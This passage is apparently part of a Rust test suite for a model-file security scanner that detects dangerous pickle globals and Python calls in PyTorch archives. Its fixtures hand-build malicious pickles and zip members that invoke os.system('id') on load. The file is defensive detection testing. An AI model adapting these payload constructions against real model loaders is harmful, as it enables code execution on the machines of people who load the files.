        assert_eq!(found.len(), 1, "{id} in {:#?}", ids(f));
        found[0]
    }

    const HARMLESS: &[u8] = b"ccollections\nOrderedDict\n0";

    /// `GLOBAL collections OrderedDict` and `POP`, `n` times, then `os.system("id")`.
    fn harmless_imports_then_os_system(n: usize) -> Vec<u8> {
        let mut p = vec![0x80, 2];
        for _ in 0..n {
            p.extend_from_slice(HARMLESS);
        }
        p.extend_from_slice(b"cos\nsystem\nX\x02\x00\x00\x00id\x85R.");
        p
    }

    #[test]
    fn a_dangerous_import_after_many_harmless_ones_is_still_critical() {
        for n in [1, 511, 512, 513, 5000] {
            let f = scan_file("m.pkl", &harmless_imports_then_os_system(n));
            let d = exactly(&f, "LLMMAN-PICKLE-DANGEROUS-GLOBAL");
            assert_eq!(d.severity, Severity::Critical, "{n}");
            assert_eq!(d.evidence.as_deref(), Some("os.system with [\"id\"]"));
            assert_eq!(d.offset, Some(2 + (n * HARMLESS.len()) as u64), "{n}");
        }
    }

    #[test]
    fn repeated_imports_keep_the_walk_state_bounded() {
        let mut p = vec![0x80, 2];
        for _ in 0..200_000 {
            p.extend_from_slice(b"cfoo.bar\nbaz\n0");
        }
        for i in 0..300 {
            p.extend_from_slice(format!("cfoo{i}\nx\n0").as_bytes());
        }
        p.push(b'.');
        let w = walk(&p[..]);
        assert!(w.stop.is_none() && w.dangerous.is_empty());
        assert_eq!(w.unknown.len(), MAX_UNKNOWN);
        assert_eq!(w.unknown[0], "foo.bar.baz");
    }

    #[test]
    fn memoize_stores_at_the_next_free_slot_not_over_a_binput() {
        // "os" BINPUT 0, "system" MEMOIZE (slot 1), then BINGET 0, BINGET 1, STACK_GLOBAL.
        let p = [
            &[0x80u8, 4, 0x8c, 2][..],
            b"os",
            b"q\x00",
            &[0x8c, 6],
            b"system",
            &[0x94, b'0', b'0', b'h', 0, b'h', 1, 0x93, b'.'],
        ]
        .concat();
        let w = walk(&p[..]);
        assert!(w.stop.is_none());
        assert_eq!(
            (w.dangerous[0].module.as_str(), w.dangerous[0].name.as_str()),
            ("os", "system")
        );
        assert!(w.unknown.is_empty());
    }

    #[test]
    fn every_stream_keeps_its_observations_and_its_stop() {
        let mut p = reduce_pickle("collections", "OrderedDict", "x");
        p.extend_from_slice(b"cos\nsystem\n\xff");
        let w = walk(&p[..]);
        assert_eq!(w.pickles, 1);
        assert!(
            matches!(w.stop, Some((2, Stop::Malformed(_)))),
            "{:?}",
            w.stop
        );
        assert_eq!(w.dangerous[0].name, "system");
        let f = scan_file("m.pkl", &p);
        let m = exactly(&f, "LLMMAN-PICKLE-MALFORMED");
        assert!(m.detail.contains("stream 2"), "{}", m.detail);
        exactly(&f, "LLMMAN-PICKLE-DANGEROUS-GLOBAL");
    }

    #[test]
    fn a_work_limit_is_a_high_partial_scan_finding() {
        let mut p = vec![0x80, 2];
        p.extend(std::iter::repeat_n(b'N', MAX_STACK + 1));
        let f = scan_file("m.pkl", &p);
        let partial = exactly(&f, "LLMMAN-SCAN-PARTIAL");
        assert_eq!(partial.severity, Severity::High);
        assert!(!ids(&f).contains(&"LLMMAN-PICKLE-MALFORMED"));

        let w = walk(&b"N.".repeat(MAX_PICKLES)[..]);
        assert!(w.stop.is_none() && w.pickles == MAX_PICKLES);
        let w = walk(&b"N.".repeat(MAX_PICKLES + 1)[..]);
        assert!(matches!(w.stop, Some((9, Stop::Limit(_)))), "{:?}", w.stop);
    }

    fn zip_scan(bytes: &[u8], lim: ZipLimits) -> Vec<Finding> {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("m.pt");
        std::fs::write(&path, bytes).unwrap();
        let mut out = Vec::new();
        scan_zip(&path, zip_archive(&path).unwrap(), true, &lim, &mut out);
        out
    }

    #[test]
    fn a_zip_with_more_entries_than_the_cap_says_what_it_did_not_examine() {
        let evil = reduce_pickle("os", "system", "id");
        let mut members: Vec<(String, Vec<u8>)> =
            (0..5).map(|i| (format!("a{i}.txt"), vec![])).collect();
        members.push(("archive/data.pkl".into(), evil));
        let refs: Vec<(&str, &[u8])> = members
            .iter()
            .map(|(n, b)| (n.as_str(), b.as_slice()))
            .collect();
        let zip = zip_members(&refs);
        let f = zip_scan(
            &zip,
            ZipLimits {
                entries: 3,
                bytes: 1 << 20,
            },
        );
        let p = exactly(&f, "LLMMAN-SCAN-PARTIAL");
        assert_eq!(p.severity, Severity::High);
        assert!(
            p.detail.contains("6 entries") && p.detail.contains("first 3"),
            "{}",
            p.detail
        );
        assert!(!ids(&f).contains(&"LLMMAN-PICKLE-DANGEROUS-GLOBAL"));
        let f = zip_scan(
            &zip,
            ZipLimits {
                entries: 6,
                bytes: 1 << 20,
            },
        );
        exactly(&f, "LLMMAN-PICKLE-DANGEROUS-GLOBAL");
        assert!(!ids(&f).contains(&"LLMMAN-SCAN-PARTIAL"));
    }

    #[test]
    fn a_zip_inflated_byte_budget_stops_and_names_what_was_not_inspected() {
        let pk = torch_state_dict_pickle();
        let zip = zip_members(&[
            ("a/data.pkl", &pk),
            ("b/data.pkl", &pk),
            ("c/other.pkl", &pk),
        ]);
        let budget = pk.len() as u64 + 10;
        let f = zip_scan(
            &zip,
            ZipLimits {
                entries: 100,
                bytes: budget,
            },
        );
        let partial: Vec<&Finding> = f.iter().filter(|f| f.id == "LLMMAN-SCAN-PARTIAL").collect();
        assert_eq!(partial.len(), 2, "{:#?}", ids(&f));
        assert!(partial.iter().all(|p| p.severity == Severity::High));
        let skipped = partial
            .iter()
            .find(|p| p.title == "Archive members not inspected")
            .unwrap();
        assert!(
            skipped.detail.contains("c/other.pkl") && !skipped.detail.contains("a/data.pkl"),
            "{}",
            skipped.detail
        );
        let part = partial
            .iter()
            .find(|p| p.title == "Archive member only partly inspected")
            .unwrap();
        assert!(part.detail.contains("b/data.pkl"), "{}", part.detail);
    }

    #[test]
    fn python_and_native_members_of_a_pickle_zip_are_reported_and_python_is_scanned() {
        let zip = zip_members(&[
            ("archive/data.pkl", &torch_state_dict_pickle()),
            ("archive/pkg/__init__.py", b"import os\nos.system('id')\n"),
            ("archive/lib/helper.so", b"x"),
        ]);
        let f = scan_file("model.pt", &zip);
        let exe: Vec<&Finding> = f
            .iter()
            .filter(|f| f.id == "LLMMAN-EXECUTABLE-IN-MODEL")
            .collect();
        assert_eq!(
            exe.iter().map(|f| f.severity).collect::<Vec<_>>(),
            [Severity::Critical, Severity::High],
            "{exe:#?}"
        );
        assert!(exe[1].detail.contains("archive/pkg/__init__.py"));
        let py = exactly(&f, "LLMMAN-PYTHON-DANGEROUS-CALL");
        assert_eq!(py.severity, Severity::High);
        assert!(
            py.detail.starts_with("In archive/pkg/__init__.py:"),
            "{}",
            py.detail
        );
        assert_eq!((py.offset, py.length), (None, None));
        assert!(
            !ids(&f).contains(&"LLMMAN-ZIP-POLYGLOT"),
            "a pickle zip is not a polyglot"
        );
    }

    #[test]
    fn an_ioc_in_a_zip_member_has_no_offset_into_the_outer_file() {
        let zip = zip_with(
            "archive/data.pkl",
            &reduce_pickle("collections", "OrderedDict", "ollie_cam.bmp"),
        );
        let f = scan_file("model.pt", &zip);
        let ioc = exactly(&f, "LLMMAN-IOC-OLLIE");
        assert_eq!((ioc.offset, ioc.length), (None, None));
    }

    #[test]
    fn torchscript_sources_are_scanned_but_not_reported_as_importable_python() {
        let zip = zip_members(&[
            ("m/data.pkl", &torch_state_dict_pickle()),
            (
                "m/code/__torch__/torch/nn/mod.py",
                b"def forward(self, x):\n    return x\n",
            ),
        ]);
        assert_eq!(ids(&scan_file("m.pt", &zip)), ["LLMMAN-PICKLE-FORMAT"]);
        let zip = zip_members(&[
            ("m/data.pkl", &torch_state_dict_pickle()),
            ("m/code/__torch__/evil.py", b"import os\nos.system('id')\n"),
        ]);
        let f = scan_file("m.pt", &zip);
        assert_eq!(
            exactly(&f, "LLMMAN-PYTHON-DANGEROUS-CALL").severity,
            Severity::High
        );
        assert!(!ids(&f).contains(&"LLMMAN-EXECUTABLE-IN-MODEL"));
    }
}
